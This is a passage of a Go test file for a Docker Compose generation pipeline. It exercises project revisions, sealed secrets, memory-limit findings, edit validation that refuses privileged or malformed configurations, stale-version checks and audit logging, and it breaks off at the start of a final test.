package pipeline

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"maps"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"testing"

	"github.com/aiulian25/composewright/internal/config"
	"github.com/aiulian25/composewright/internal/extract"
	"github.com/aiulian25/composewright/internal/fetch"
	"github.com/aiulian25/composewright/internal/policy"
	"github.com/aiulian25/composewright/internal/rules"
	"github.com/aiulian25/composewright/internal/sandbox"
	"github.com/aiulian25/composewright/internal/store"
)

// recorder keeps everything an observer is told.
type recorder struct {
	mutex sync.Mutex
	steps []string
	facts int
	lines []sandbox.Line
}

func (recorder *recorder) observer() Observer {
	return Observer{
		Step: func(step Step) {
			recorder.mutex.Lock()
			defer recorder.mutex.Unlock()
			recorder.steps = append(recorder.steps, step.Name+":"+step.State)
		},
		Facts: func(facts *extract.Facts, _ *fetch.Source) {
			recorder.mutex.Lock()
			defer recorder.mutex.Unlock()
			recorder.facts++
			if strings.Contains(facts.Summary.Text+strings.Join(facts.Files, ""), "test123") {
				panic("unredacted facts")
			}
		},
		Line: func(line sandbox.Line) {
			recorder.mutex.Lock()
			defer recorder.mutex.Unlock()
			recorder.lines = append(recorder.lines, line)
		},
	}
}

func generated(t *testing.T, dependencies Dependencies) *Result {
	t.Helper()
	options := testOptions()
	options.RunSandbox = false
	result, err := Generate(context.Background(), dependencies, options)
	if err != nil {
		t.Fatal(err)
	}
	return result
}

func TestGenerateReportsEveryStage(t *testing.T) {
	dependencies := testDependencies(t, &scriptedDocker{states: []string{healthy}})
	recorded := &recorder{}
	dependencies.Observer = recorded.observer()
	result := generated(t, dependencies)
	want := "fetch:running fetch:done extract:running extract:done plan:running plan:done images:skipped model:skipped policy:running policy:done render:running render:done"
	if got := strings.Join(recorded.steps, " "); got != want || recorded.facts != 1 {
		t.Fatalf("steps %q (facts %d), want %q", got, recorded.facts, want)
	}
	if result.Generation.FactsJSON == "" || strings.Contains(result.Generation.FactsJSON, "test123") {
		t.Fatal("facts were not stored, or stored unredacted")
	}
	stored, err := Load(context.Background(), dependencies.Workspace, "miniflux")
	if err != nil || stored.Facts == nil || len(stored.Facts.ComposeFiles) == 0 {
		t.Fatalf("stored facts: %v", err)
	}
}

func TestReviseRendersANewGeneration(t *testing.T) {
	dependencies := testDependencies(t, &scriptedDocker{states: []string{healthy}})
	first := generated(t, dependencies)
	ctx := context.Background()
	before, _ := Load(ctx, dependencies.Workspace, "miniflux")
	revision := Revision{ExposeVia: "lan", PublicHost: "rss.example.com", Values: map[string]string{"ADMIN_USERNAME": "boss", "DATABASE_URL": "postgres://miniflux:${POSTGRES_PASSWORD}@db/feeds"},
		Regenerate: []string{"ADMIN_PASSWORD"}, Add: []Variable{{Key: "LOG_LEVEL", Value: "debug"}, {Key: "SMTP_PASSWORD", Value: "mail-secret-123"}}}
	result, err := Revise(ctx, dependencies, "miniflux", revision)
	if err != nil {
		t.Fatal(err)
	}
	after, err := Load(ctx, dependencies.Workspace, "miniflux")
	if err != nil {
		t.Fatal(err)
	}
	regeneration, err := after.Regeneration(nil, "")
	if err != nil {
		t.Fatal(err)
	}
	checks := map[string]bool{
		"public address kept":          after.Options.PublicHost == "rss.example.com" && regeneration.PublicHost == "rss.example.com",
		"a new generation":             after.Generation.ID != first.Generation.ID && result.Generation.ID == after.Generation.ID,
		"value changed":                after.Values["ADMIN_USERNAME"] == "boss",
		"connection string changed":    strings.HasSuffix(after.Values["DATABASE_URL"], "@db/feeds"),
		"secret regenerated":           after.Values["ADMIN_PASSWORD"] != before.Values["ADMIN_PASSWORD"] && len(after.Values["ADMIN_PASSWORD"]) == 24,
		"other secret kept":            after.Values["POSTGRES_PASSWORD"] == before.Values["POSTGRES_PASSWORD"],
		"typed secret stored":          after.Values["SMTP_PASSWORD"] == "mail-secret-123",
		"typed secret not in the plan": !strings.Contains(after.Generation.IRJSON, "mail-secret-123"),
		"variable added to the app":    strings.Contains(after.Generation.ComposeYAML, `LOG_LEVEL: "${LOG_LEVEL}"`),
		"exposure applied":             after.Options.ExposeVia == "lan" && strings.Contains(after.Generation.ComposeYAML, `- "8080:8080/tcp"`),
		"facts carried over":           after.Generation.FactsJSON == before.Generation.FactsJSON,
		"engine carried over":          after.Generation.Engine == before.Generation.Engine,
	}
	for name, ok := range checks {
		if !ok {
			t.Errorf("%s", name)
		}
	}
	if t.Failed() {
		t.Logf("compose after the revision:\n%s", after.Generation.ComposeYAML)
	}
	entries, err := dependencies.Workspace.Store.AuditPage(ctx, store.AuditFilter{ProjectID: after.Project.ID, Limit: 10})
	if err != nil || entries[0].Action != store.ActionRevise {
		t.Fatalf("revision not audited: %+v %v", entries, err)
	}
	for name, bad := range map[string]Revision{
		"generated secret as a value":  {Values: map[string]string{"ADMIN_PASSWORD": "x"}},
		"unknown variable":             {Values: map[string]string{"NOPE": "x"}},
		"generated secret typed in":    {Secrets: map[string]string{"POSTGRES_PASSWORD": "x"}},
		"plain value regenerated":      {Regenerate: []string{"ADMIN_USERNAME"}},
		"duplicate variable":           {Add: []Variable{{Key: "DEBUG", Value: "0"}}},
		"unknown need":                 {AllowNeeds: []string{"everything"}},
		"public address with a scheme": {PublicHost: "https://rss.example.com"},
		"public address in capitals":   {PublicHost: "RSS.example.com"},
		"public address up a folder":   {PublicHost: "home.example.com/.."},
	} {
		if _, err := Revise(ctx, dependencies, "miniflux", bad); err == nil {
			t.Errorf("%s accepted", name)
		}
	}
	if _, err := Revise(ctx, dependencies, "miniflux", Revision{Ports: map[string]int{"miniflux:9999": 8081}}); !errors.Is(err, ErrUnknownPort) {
		t.Errorf("a host port for a port the plan lacks: %v", err)
	}
}

func TestObservedPeakOffersALargerLimit(t *testing.T) {
	named := `{"Service":"miniflux","Name":"cw-miniflux-1","State":"running","Health":"healthy"}` + "\n" +
		`{"Service":"db","Name":"cw-db-1","State":"running","Health":"healthy"}`
	docker := &scriptedDocker{states: []string{named}, stats: `{"Name":"cw-miniflux-1","MemUsage":"900MiB / 1GiB","CPUPerc":"20%"}` + "\n" +
		`{"Name":"cw-db-1","MemUsage":"40MiB / 1GiB","CPUPerc":"1%"}`}
	dependencies := testDependencies(t, docker)
	generated(t, dependencies)
	ctx := context.Background()
	if _, err := ApproveAndValidate(ctx, dependencies, "miniflux", "web"); err != nil {
		t.Fatal(err)
	}
	observed := func() policy.Report {
		t.Helper()
		stored, err := Load(ctx, dependencies.Workspace, "miniflux")
		if err != nil {
			t.Fatal(err)
		}
		report, err := Observed(ctx, stored, dependencies.Workspace.Store)
		if err != nil {
			t.Fatal(err)
		}
		return report
	}
	miniflux := func() policy.Finding {
		t.Helper()
		findings := observed().Findings
		index := slices.IndexFunc(findings, func(finding policy.Finding) bool { return finding.Service == "miniflux" })
		if index < 0 {
			t.Fatalf("no finding for miniflux: %+v", findings)
		}
		return findings[index]
	}
	tight := miniflux()
	if tight.Severity != policy.Warn || tight.MemoryLimit == "" {
		t.Fatalf("no tight-limit finding: %+v", tight)
	}
	limit := tight.MemoryLimit
	result, err := Revise(ctx, dependencies, "miniflux", Revision{MemoryLimits: map[string]string{"miniflux": limit}})
	if err != nil {
		t.Fatal(err)
	}
	if fits := miniflux(); !strings.Contains(string(result.Files.Compose), "mem_limit: "+limit) || fits.Severity != policy.OK {
		t.Fatalf("limit %s not applied: %+v\n%s", limit, fits, result.Files.Compose)
	}
	for name, bad := range map[string]struct {
		limits map[string]string
		want   error
	}{"unknown service": {map[string]string{"nope": "1g"}, ErrUnknownService}, "not a size": {map[string]string{"miniflux": "lots"}, ErrNotASize}} {
		if _, err := Revise(ctx, dependencies, "miniflux", Revision{MemoryLimits: bad.limits}); !errors.Is(err, bad.want) {
			t.Errorf("%s: got %v, want %v", name, err, bad.want)
		}
	}
}

func TestPeaksSkipsRunsThatMeasuredNothing(t *testing.T) {
	ctx := context.Background()
	database := testDependencies(t, &scriptedDocker{}).Workspace.Store
	project, err := database.SaveProject(ctx, store.Project{Name: "app", Slug: "app", Status: store.StatusPassed})
	if err != nil {
		t.Fatal(err)
	}
	run := func(result string, peak int64) store.Generation {
		verdict, err := json.Marshal(sandbox.Verdict{Result: result, Services: []sandbox.ServiceState{{Service: "app", PeakMemoryBytes: peak}}})
		if err != nil {
			t.Fatal(err)
		}
		return store.Generation{ProjectID: project.ID, ValidationJSON: string(verdict)}
	}
	const measured = 300 << 20
	// Oldest first: the newest passing run measured nothing, a failed one
	// measured much, one never ran, and an older passing one measured.
	for _, generation := range []store.Generation{run(sandbox.ResultPass, 700<<20), run(sandbox.ResultPass, measured), {ProjectID: project.ID},
		run(sandbox.ResultFail, 900<<20), run(sandbox.ResultPass, 0)} {
		if _, err := database.AddGeneration(ctx, generation, nil); err != nil {
			t.Fatal(err)
		}
	}
	got, err := peaks(ctx, database, project.ID)
	if err != nil || got["app"] != measured {
		t.Fatalf("peaks %v, want app at %d: %v", got, measured, err)
	}
	if none, err := peaks(ctx, database, "another-project"); err != nil || len(none) != 0 {
		t.Fatalf("a project with no runs: %v %v", none, err)
	}
}

// TestPublicHostFollowsEveryRevision: an address given to gen feeds the URL
// variable, a blank one on the Review gives the published port back, and the
// plan's own compose.yaml routes the address set, so it is no person's edit.
// A URL an earlier Review pinned only by sending back the one it showed
// follows a new address; one a person typed stays.
func TestPublicHostFollowsEveryRevision(t *testing.T) {
	dependencies := testDependencies(t, &scriptedDocker{states: []string{healthy}})
	dependencies.Config.Profile.Networks = []config.ProfileNetwork{{Name: "proxy", Kind: "proxy", Provider: "traefik"}}
	directory := t.TempDir()
	compose := "services:\n  app:\n    image: docker.io/library/nginx:1.27\n    ports: [\"8080:80\"]\n    environment:\n      BASE_URL: ${BASE_URL}\n"
	for name, content := range map[string]string{"compose.yaml": compose, ".env.example": "BASE_URL=http://localhost:8080\n"} {
		if err := os.WriteFile(filepath.Join(directory, name), []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	ctx := context.Background()
	if _, err := Generate(ctx, dependencies, Options{Source: directory, Name: "rss", PublicHost: "rss.example.com"}); err != nil {
		t.Fatal(err)
	}
	baseURL := func() string {
		stored, err := Load(ctx, dependencies.Workspace, "rss")
		if err != nil {
			t.Fatal(err)
		}
		return stored.Values["BASE_URL"]
	}
	if got := baseURL(); got != "https://rss.example.com" {
		t.Fatalf("gen with an address: BASE_URL %q", got)
	}
	if _, err := Revise(ctx, dependencies, "rss", Revision{ExposeVia: "local"}); err != nil {
		t.Fatal(err)
	}
	if got := baseURL(); got != "http://localhost:8080" {
		t.Fatalf("a blank address kept BASE_URL %q", got)
	}
	if _, err := Revise(ctx, dependencies, "rss", Revision{ExposeVia: "none", Networks: []string{"proxy"}, PublicHost: "rss.example.com"}); err != nil {
		t.Fatal(err)
	}
	stored, err := Load(ctx, dependencies.Workspace, "rss")
	if err != nil {
		t.Fatal(err)
	}
	planned, err := PlanCompose(dependencies.Config, dependencies.Version, stored)
	if err != nil || !strings.Contains(string(planned), "Host(`rss.example.com`)") {
		t.Fatalf("the plan's compose.yaml does not route the address (%v):\n%s", err, planned)
	}
	routed := Revision{ExposeVia: "none", Networks: []string{"proxy"}}
	for _, step := range []struct{ publicHost, typed, want string }{
		{publicHost: "rss.example.com", typed: "https://rss.example.com", want: "https://rss.example.com"},
		{publicHost: "home.example.com/rss", want: "https://home.example.com/rss"},
		{publicHost: "home.example.com/rss", typed: "https://feeds.example.org", want: "https://feeds.example.org"},
		{publicHost: "rss.example.com", want: "https://feeds.example.org"},
	} {
		revision := routed
		revision.PublicHost = step.publicHost
		if step.typed != "" {
			revision.Values = map[string]string{"BASE_URL": step.typed}
		}
		if _, err := Revise(ctx, dependencies, "rss", revision); err != nil {
			t.Fatal(err)
		}
		if got := baseURL(); got != step.want {
			t.Fatalf("address %s, typed %q: BASE_URL %q, want %q", step.publicHost, step.typed, got, step.want)
		}
	}
}

// TestTypedCredentialIsSealed: a password typed into a value shown as plain
// text, on the Review page or in the editor, is stored sealed and leaves the
// plan.
func TestTypedCredentialIsSealed(t *testing.T) {
	dependencies := testDependencies(t, &scriptedDocker{states: []string{healthy}})
	generated(t, dependencies)
	ctx := context.Background()
	const typed = "postgres://miniflux:hunter22@db/feeds"
	if _, err := Revise(ctx, dependencies, "miniflux", Revision{ExposeVia: "lan", Values: map[string]string{"DATABASE_URL": typed}}); err != nil {
		t.Fatal(err)
	}
	after, err := Load(ctx, dependencies.Workspace, "miniflux")
	if err != nil {
		t.Fatal(err)
	}
	variables, err := storedVariables(ctx, dependencies.Workspace.Store, "miniflux")
	if err != nil {
		t.Fatal(err)
	}
	sealed := slices.ContainsFunc(variables, func(variable store.EnvVar) bool { return variable.Key == "DATABASE_URL" && variable.Secret })
	if !sealed || after.Values["DATABASE_URL"] != typed || strings.Contains(after.Generation.IRJSON, "hunter22") {
		t.Fatalf("typed credential not sealed: %+v", variables)
	}
}

func TestApproveAndValidate(t *testing.T) {
	docker := &scriptedDocker{states: []string{unhealthy, healthy}}
	dependencies := testDependencies(t, docker)
	dependencies.Repairer = &fakeRepairer{}
	generated(t, dependencies)
	recorded := &recorder{}
	dependencies.Observer = recorded.observer()
	result, err := ApproveAndValidate(context.Background(), dependencies, "miniflux", "web")
	if err != nil {
		t.Fatal(err)
	}
	steps := strings.Join(recorded.steps, " ")
	if len(result.Verdicts) != 2 || !result.Verdicts[1].Passed() || status(t, dependencies) != store.StatusPassed {
		t.Fatalf("verdicts %d, status %s", len(result.Verdicts), status(t, dependencies))
	}
	if steps != "validate:running validate:failed repair:running repair:done validate:running validate:done" {
		t.Fatalf("steps %q", steps)
	}
	if len(recorded.lines) == 0 || recorded.lines[0].Source != sandbox.SourceSandbox {
		t.Fatalf("no live lines: %+v", recorded.lines)
	}
	entries, _ := dependencies.Workspace.Store.AuditPage(context.Background(), store.AuditFilter{ProjectID: result.Project.ID, Limit: 20})
	approvals := 0
	for _, entry := range entries {
		if entry.Action == store.ActionApprove && entry.Details["via"] == "web" {
			approvals++
		}
	}
	if approvals != 1 {
		t.Fatalf("%d web approvals audited", approvals)
	}
}

// TestPassRemovesEarlierDrafts: two untested versions, then a pass of the
// newest: the draft before it is removed and the run's audit entry counts it.
func TestPassRemovesEarlierDrafts(t *testing.T) {
	ctx := context.Background()
	dependencies := testDependencies(t, &scriptedDocker{states: []string{healthy}})
	generated(t, dependencies)
	generated(t, dependencies)
	result, err := ApproveAndValidate(ctx, dependencies, "miniflux", "web")
	if err != nil {
		t.Fatal(err)
	}
	generations, err := dependencies.Workspace.Store.Generations(ctx, result.Project.ID)
	if err != nil || len(generations) != 1 || generations[0].Number != 2 {
		t.Fatalf("versions after the pass: %+v %v", generations, err)
	}
	entries, err := dependencies.Workspace.Store.AuditPage(ctx, store.AuditFilter{ProjectID: result.Project.ID, Limit: 20})
	if err != nil {
		t.Fatal(err)
	}
	counted := slices.ContainsFunc(entries, func(entry store.AuditEntry) bool {
		return entry.Action == store.ActionValidate && fmt.Sprint(entry.Details[draftsRemovedKey]) == "1"
	})
	if !counted {
		t.Fatalf("no validate entry counts the removed draft: %+v", entries)
	}
}

func TestApproveRefusesABlockedPlan(t *testing.T) {
	dependencies := testDependencies(t, &scriptedDocker{states: []string{healthy}})
	options := Options{Source: minifluxFiles, RunSandbox: false}
	if _, err := Generate(context.Background(), dependencies, options); err != nil {
		t.Fatal(err)
	}
	if _, err := ApproveAndValidate(context.Background(), dependencies, "miniflux", "web"); !errors.Is(err, ErrBlocked) {
		t.Fatalf("a blocked plan was approved: %v", err)
	}
}

// TestOwnEnvValuesAreKept: in a person's own folder or upload, real secrets
// from their .env are kept, stored encrypted and never put in the plan;
// placeholders are generated; the same file from a repository is a sample.
func TestOwnEnvValuesAreKept(t *testing.T) {
	const own = "MyOwnDbPassword-7c2f"
	directory := t.TempDir()
	files := map[string]string{
		"compose.yaml": "services:\n  app:\n    image: docker.io/library/nextcloud:31\n    environment:\n      POSTGRES_PASSWORD: ${POSTGRES_PASSWORD}\n" +
			"      NEXTCLOUD_ADMIN_PASSWORD: ${NEXTCLOUD_ADMIN_PASSWORD}\n      POSTGRES_HOST: db\n    depends_on: [db]\n" +
			"  db:\n    image: docker.io/library/postgres:17\n    environment:\n      POSTGRES_PASSWORD: ${POSTGRES_PASSWORD}\n",
		".env": "POSTGRES_PASSWORD=" + own + "\nNEXTCLOUD_ADMIN_PASSWORD=changeme\n",
	}
	for name, content := range files {
		if err := os.WriteFile(filepath.Join(directory, name), []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	dependencies := testDependencies(t, &scriptedDocker{})
	result, err := Generate(context.Background(), dependencies, Options{Source: directory, Name: "own"})
	if err != nil {
		t.Fatal(err)
	}
	if result.Values["POSTGRES_PASSWORD"] != own || !strings.Contains(string(result.Files.Env), own) {
		t.Fatalf("the person's own password was not kept: %q", result.Values["POSTGRES_PASSWORD"])
	}
	if admin := result.Values["NEXTCLOUD_ADMIN_PASSWORD"]; admin == "" || admin == "changeme" {
		t.Fatalf("a placeholder was kept: %q", admin)
	}
	plan, _ := json.Marshal(result.Plan)
	if strings.Contains(string(plan), own) {
		t.Fatal("an own secret reached the plan")
	}
	if kept := rules.OwnSecrets(result.Facts, &fetch.Source{Kind: fetch.SourceGitHub}); len(kept) != 0 {
		t.Fatalf("a repository's .env was treated as the person's own: %v", kept)
	}
}

// TestSaveEdit: compose.yaml and .env edited side by side save as a version
// made by hand, and a secret's placeholder keeps the stored value; YAML
// Compose cannot load, a privilege, a variable the .env lacks, a tab and a
// line that is no assignment are refused at their lines.
func TestSaveEdit(t *testing.T) {
	dependencies := testDependencies(t, &scriptedDocker{})
	first := generated(t, dependencies)
	ctx := context.Background()
	stored, err := Load(ctx, dependencies.Workspace, "miniflux")
	if err != nil {
		t.Fatal(err)
	}
	const mask = "<hidden>"
	shown, err := stored.EnvFile(mask)
	if err != nil || !strings.Contains(string(shown), mask) {
		t.Fatalf("no secret is masked: %v\n%s", err, shown)
	}
	compose := strings.Replace(string(first.Files.Compose), "restart: unless-stopped", "restart: always", 1)
	env := strings.Replace(string(shown), "ADMIN_USERNAME=admin", "ADMIN_USERNAME=boss", 1) + "EXTRA_FLAG=on\n"
	_, check, err := SaveEdit(ctx, dependencies, "miniflux", Edit{Compose: []byte(compose), Env: env, Mask: mask})
	if err != nil || check.Refused() || !check.Parses || !check.Defined || check.RulesPassed != check.Rules {
		t.Fatalf("a harmless edit: %v %+v", err, check)
	}
	saved, err := Load(ctx, dependencies.Workspace, "miniflux")
	if err != nil {
		t.Fatal(err)
	}
	generations, err := dependencies.Workspace.Store.Generations(ctx, saved.Project.ID)
	if err != nil {
		t.Fatal(err)
	}
	_, added := saved.Plan.EnvEntry("EXTRA_FLAG")
	checks := map[string]bool{
		"compose as written":   saved.Generation.ComposeYAML == compose,
		"made by hand":         saved.Generation.Engine == EngineManual && saved.Options.Edited,
		"value changed":        saved.Values["ADMIN_USERNAME"] == "boss",
		"variable added":       added && saved.Values["EXTRA_FLAG"] == "on",
		"secret kept":          saved.Values["ADMIN_PASSWORD"] != "" && saved.Values["ADMIN_PASSWORD"] == stored.Values["ADMIN_PASSWORD"],
		"earlier version kept": len(generations) == 2,
	}
	for name, ok := range checks {
		if !ok {
			t.Errorf("%s", name)
		}
	}
	privileged := strings.Replace(compose, "restart: always", "restart: always\n    privileged: true", 1)
	undefined := strings.Replace(compose, `DEBUG: "${DEBUG}"`, `DEBUG: "${NOT_IN_ENV}"`, 1)
	refused := map[string]Edit{
		"broken YAML":       {Compose: []byte("services: [not, a, map"), Env: env, Mask: mask},
		"privileged":        {Compose: []byte(privileged), Env: env, Mask: mask},
		"missing variable":  {Compose: []byte(undefined), Env: env, Mask: mask},
		"tab":               {Compose: []byte(strings.Replace(compose, "restart: always", "restart:\talways", 1)), Env: env, Mask: mask},
		"not an assignment": {Compose: []byte(compose), Env: env + "not an assignment\n", Mask: mask},
	}
	results := map[string]EditCheck{}
	for name, edit := range refused {
		_, check, err := SaveEdit(ctx, dependencies, "miniflux", edit)
		if !errors.Is(err, ErrEditRefused) || !check.Refused() {
			t.Errorf("%s was saved: %v", name, err)
		}
		results[name] = check
	}
	if results["broken YAML"].Parses || results["broken YAML"].Problems[0].Line != 1 {
		t.Errorf("broken YAML: %+v", results["broken YAML"])
	}
	review := slices.ContainsFunc(results["privileged"].Problems, func(problem EditProblem) bool { return problem.Review })
	if !review || results["privileged"].RulesPassed == results["privileged"].Rules {
		t.Errorf("privileged: true was not sent to the Review step: %+v", results["privileged"])
	}
	line := slices.Index(strings.Split(undefined, "\n"), `      DEBUG: "${NOT_IN_ENV}"`) + 1
	missing := slices.ContainsFunc(results["missing variable"].Problems, func(problem EditProblem) bool {
		return problem.Line == line && strings.Contains(problem.Message, "NOT_IN_ENV")
	})
	if results["missing variable"].Defined || !missing {
		t.Errorf("an undefined variable was not pointed at line %d: %+v", line, results["missing variable"])
	}
	latest, _ := Load(ctx, dependencies.Workspace, "miniflux")
	if latest.Generation.ID != saved.Generation.ID {
		t.Fatal("a refused edit was stored")
	}
	shownAgain, _ := latest.EnvFile(mask)
	if _, _, err := SaveEdit(ctx, dependencies, "miniflux", Edit{Compose: []byte(compose), Env: string(shownAgain), Mask: mask}); err != nil {
		t.Fatal(err)
	}
	if again, _ := Load(ctx, dependencies.Workspace, "miniflux"); again.Generation.ID != saved.Generation.ID {
		t.Fatal("saving the version as it was added another")
	}
}

// TestEditComposeChecksLikeTheFilesPage: the Review page's editor refuses
// what the Files page's editor refuses, so one file is never saved on one
// page and refused on the other: a variable the .env does not define, and a
// tab, which YAML takes inside quotes but the editors do not.
func TestEditComposeChecksLikeTheFilesPage(t *testing.T) {
	dependencies := testDependencies(t, &scriptedDocker{})
	first := generated(t, dependencies)
	ctx := context.Background()
	stored, err := Load(ctx, dependencies.Workspace, "miniflux")
	if err != nil {
		t.Fatal(err)
	}
	env, err := stored.EnvFile(Revealed)
	if err != nil {
		t.Fatal(err)
	}
	for _, added := range []string{"hostname: ${UNDEFINED}", "hostname: \"a\tb\""} {
		edited := strings.Replace(string(first.Files.Compose), "restart: unless-stopped", "restart: unless-stopped\n    "+added, 1)
		if _, err := EditCompose(ctx, dependencies, "miniflux", []byte(edited), ""); !errors.Is(err, ErrComposeInvalid) {
			t.Errorf("the Review page saved %q: %v", added, err)
		}
		if _, _, err := SaveEdit(ctx, dependencies, "miniflux", Edit{Compose: []byte(edited), Env: string(env)}); !errors.Is(err, ErrEditRefused) {
			t.Errorf("the Files page saved %q: %v", added, err)
		}
	}
	if latest, err := Load(ctx, dependencies.Workspace, "miniflux"); err != nil || latest.Generation.ID != stored.Generation.ID {
		t.Fatalf("a refused edit became a version: %v", err)
	}
}

// TestEditCompose: a person's compose.yaml becomes the version the test
// runs; an edit that adds a privilege is blocked by the gate, YAML Compose
// cannot load is refused, and a Review change renders from the plan again.
func TestEditCompose(t *testing.T) {
	dependencies := testDependencies(t, &scriptedDocker{})
	first := generated(t, dependencies)
	ctx := context.Background()
	edited := strings.Replace(string(first.Files.Compose), "restart: unless-stopped", "restart: always", 1)
	if edited == string(first.Files.Compose) {
		t.Fatal("the rendered file has no restart policy to edit")
	}
	result, err := EditCompose(ctx, dependencies, "miniflux", []byte(edited), "")
	if err != nil || result.Report.Blocked() {
		t.Fatalf("a harmless edit: %v %+v", err, result.Report.Findings)
	}
	stored, err := Load(ctx, dependencies.Workspace, "miniflux")
	if err != nil || stored.Generation.ComposeYAML != edited || !stored.Options.Edited {
		t.Fatalf("the edit is not the stored version: %v edited=%v", err, stored.Options.Edited)
	}
	privileged := strings.Replace(edited, "restart: always", "restart: always\n    privileged: true", 1)
	result, err = EditCompose(ctx, dependencies, "miniflux", []byte(privileged), "")
	if err != nil || !result.Report.Blocked() {
		t.Fatalf("privileged: true passed the gate: %v %+v", err, result.Report.Findings)
	}
	if _, err := EditCompose(ctx, dependencies, "miniflux", []byte("services: [not, a, map"), ""); !errors.Is(err, ErrComposeInvalid) {
		t.Fatalf("broken YAML: %v", err)
	}
	if _, err := Revise(ctx, dependencies, "miniflux", Revision{}); err != nil {
		t.Fatal(err)
	}
	stored, _ = Load(ctx, dependencies.Workspace, "miniflux")
	if stored.Options.Edited || stored.Generation.ComposeYAML == privileged {
		t.Fatal("a Review change kept the edited file instead of rendering the plan")
	}
}

// TestBenignPatternsTravelWithTheProject: a stored pattern stops its line
// failing the next run, keeps the files as they were, survives a Review
// change and can be removed again.
func TestBenignPatternsTravelWithTheProject(t *testing.T) {
	const pattern = "FATAL: optional plugin missing"
	docker := &scriptedDocker{states: []string{healthy}, logs: "miniflux-1  | 2026-10-10T08:15:02Z " + pattern + "\n"}
	dependencies := testDependencies(t, docker)
	first := generated(t, dependencies)
	ctx := context.Background()
	if _, verdict, err := Revalidate(ctx, dependencies, "miniflux"); err != nil || verdict.Reason != sandbox.ReasonLogs {
		t.Fatalf("before the pattern: %+v %v", verdict, err)
	}
	if err := AddBenignPattern(ctx, dependencies, "miniflux", " "); !errors.Is(err, ErrEmptyPattern) {
		t.Fatalf("an empty pattern: %v", err)
	}
	for range 2 {
		if err := AddBenignPattern(ctx, dependencies, "miniflux", pattern); err != nil {
			t.Fatal(err)
		}
	}
	stored, verdict, err := Revalidate(ctx, dependencies, "miniflux")
	if err != nil || !verdict.Passed() {
		t.Fatalf("with the pattern: %+v %v", verdict, err)
	}
	if !slices.Equal(stored.Options.BenignLogPatterns, []string{pattern}) || stored.Generation.ComposeYAML != string(first.Files.Compose) {
		t.Fatalf("patterns %q, compose changed: %v", stored.Options.BenignLogPatterns, stored.Generation.ComposeYAML != string(first.Files.Compose))
	}
	if _, err := Revise(ctx, dependencies, "miniflux", Revision{}); err != nil {
		t.Fatal(err)
	}
	if stored, _ = Load(ctx, dependencies.Workspace, "miniflux"); !slices.Equal(stored.Options.BenignLogPatterns, []string{pattern}) {
		t.Fatalf("a Review change dropped the pattern: %q", stored.Options.BenignLogPatterns)
	}
	if err := RemoveBenignPattern(ctx, dependencies, "miniflux", pattern); err != nil {
		t.Fatal(err)
	}
	if stored, _ = Load(ctx, dependencies.Workspace, "miniflux"); len(stored.Options.BenignLogPatterns) != 0 {
		t.Fatalf("a removed pattern stayed: %q", stored.Options.BenignLogPatterns)
	}
}

// TestFailedRevisionChangesNothing: a revision that fails once its values
// are chosen, here a variable referring back to itself while a password is
// made anew, leaves a tested version exactly as it was: its values, its
// version, its passed status and the audit log.
func TestFailedRevisionChangesNothing(t *testing.T) {
	ctx := context.Background()
	dependencies := testDependencies(t, &scriptedDocker{states: []string{healthy}})
	generated(t, dependencies)
	if _, verdict, err := Revalidate(ctx, dependencies, "miniflux"); err != nil || !verdict.Passed() {
		t.Fatalf("revalidate: %+v %v", verdict, err)
	}
	before := load(t, dependencies, "miniflux")
	audited := func() int {
		entries, err := dependencies.Workspace.Store.AuditPage(ctx, store.AuditFilter{ProjectID: before.Project.ID})
		if err != nil {
			t.Fatal(err)
		}
		return len(entries)
	}
	logged := audited()
	revision := Revision{Base: before.Generation.ID, Values: map[string]string{"ADMIN_USERNAME": "${ADMIN_USERNAME}"}, Regenerate: []string{"ADMIN_PASSWORD"}}
	if _, err := Revise(ctx, dependencies, "miniflux", revision); err == nil {
		t.Fatal("a revision referring back to itself was saved")
	}
	after := load(t, dependencies, "miniflux")
	if after.Generation.ID != before.Generation.ID || after.Project.Status != store.StatusPassed || !maps.Equal(after.Values, before.Values) || audited() != logged {
		t.Fatalf("the failed revision changed the project: version %d, status %s, values changed %v, audit %d to %d",
			after.Generation.Number, after.Project.Status, !maps.Equal(after.Values, before.Values), logged, audited())
	}
}

// TestChangesFromAnOlderVersionAreRefused: a revision, an edit or a
// compose.yaml saved from a page opened on a version another save has
// since replaced is refused, and nothing of it is kept; the same change
// made from the latest version is saved.
func TestChangesFromAnOlderVersionAreRefused(t *testing.T) {
	ctx := context.Background()
	dependencies := testDependencies(t, &scriptedDocker{})
	generated(t, dependencies)
	opened := load(t, dependencies, "miniflux")
	if _, err := Revise(ctx, dependencies, "miniflux", Revision{Base: opened.Generation.ID, Values: map[string]string{"DEBUG": "0"}}); err != nil {
		t.Fatal(err)
	}
	latest := load(t, dependencies, "miniflux")
	stale := []error{}
	_, err := Revise(ctx, dependencies, "miniflux", Revision{Base: opened.Generation.ID, Values: map[string]string{"DEBUG": "2"}})
	stale = append(stale, err)
	shown, err := latest.EnvFile(Revealed)
	if err != nil {
		t.Fatal(err)
	}
	edit := Edit{Compose: []byte(latest.Generation.ComposeYAML + "# mine\n"), Env: string(shown), Mask: Revealed, Base: opened.Generation.ID}
	_, _, err = SaveEdit(ctx, dependencies, "miniflux", edit)
	stale = append(stale, err)
	_, err = EditCompose(ctx, dependencies, "miniflux", edit.Compose, opened.Generation.ID)
	stale = append(stale, err)
	for index, err := range stale {
		if !errors.Is(err, ErrStale) {
			t.Errorf("change %d from an older version: %v", index, err)
		}
	}
	if now := load(t, dependencies, "miniflux"); now.Generation.ID != latest.Generation.ID || now.Values["DEBUG"] != "0" {
		t.Fatalf("a refused change was kept: version %d, DEBUG %q", now.Generation.Number, now.Values["DEBUG"])
	}
	edit.Base = latest.Generation.ID
	if _, _, err := SaveEdit(ctx, dependencies, "miniflux", edit); err != nil {
		t.Fatalf("an edit of the latest version was refused: %v", err)
	}
}

// TestEveryChangeOfATestedVersionIsUntested: after a pass, a compose.yaml
// edited by hand, a changed value and a new benign log pattern each make a
// version whose DEPLOY.md, as stored and as exported, says it is not
// validated yet and which tested version it came from; a hand edit also
// says the steps follow the plan. A version an older release stored with
// its predecessor's PASS reads as untested.
// deployShown is how much of a DEPLOY.md a failure prints.
const deployShown = 400

func TestEveryChangeOfATestedVersionIsUntested(t *testing.T) {
	ctx := context.Background()
	dependencies := testDependencies(t, &scriptedDocker{states: []string{healthy}})
